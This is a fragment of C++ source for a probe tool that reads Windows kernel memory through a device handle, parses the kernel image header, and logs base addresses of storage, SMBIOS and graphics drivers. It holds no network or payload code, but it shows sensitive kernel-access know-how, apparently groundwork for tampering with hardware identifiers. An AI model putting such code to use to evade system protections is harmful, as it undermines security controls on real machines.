    if (lfanew && lfanew < 0x1000) {
        uint8_t nt[0x60] = {};
        if (KRead(dev, kbase + lfanew, nt, sizeof(nt))) {
            ts = *(uint32_t*)(nt + 0x08);
            sizeOfImage = *(uint32_t*)(nt + 0x50);
            Log("NTBASE PE: sig=0x%08X timestamp=0x%08X SizeOfImage=0x%X", *(uint32_t*)(nt), ts, sizeOfImage);
        }
    }

    // module list
    auto mods = WalkModules(dev, kbase);
    Log("MODLIST: entries=%u", (unsigned)mods.size());
    for (auto& m : mods) { std::string nm = W2U(m.name); for (auto& c : nm) c = (char)tolower((unsigned char)c); if (nm == "storport.sys") { g_storportBase = m.base; Log("STORPORT base=0x%llX size=0x%X", (unsigned long long)m.base, m.size); } }
    for (auto& m : mods) {
        std::string nm = W2U(m.name);
        LogF("MOD %-32s base=0x%016llX size=0x%X", nm.c_str(), (unsigned long long)m.base, m.size);
    }
    for (auto& m : mods) {
        std::string nm = W2U(m.name);
        std::string low; for (char c : nm) low += (char)tolower((unsigned char)c);
        if (low == "ntoskrnl.exe" || low == "hal.dll" || low == "disk.sys" || low == "classpnp.sys" || low == "storport.sys" ||
            low == "dxgkrnl.sys" || low == "dxgmms2.sys" || low == "mssmbios.sys" || low == "partmgr.sys" || low == "stornvme.sys" || low == "storvsc.sys") {
            Log("MODKEY %s base=0x%016llX size=0x%X", nm.c_str(), (unsigned long long)m.base, m.size);
        }
    }

    StepSmbios(dev, kbase);
    StepSmbiosWmi(dev, mods);
    StepDisk(dev);

    Log("== s4probe done ==");
    CloseHandle(dev);
    if (g_out) fclose(g_out);
    return 0;
}
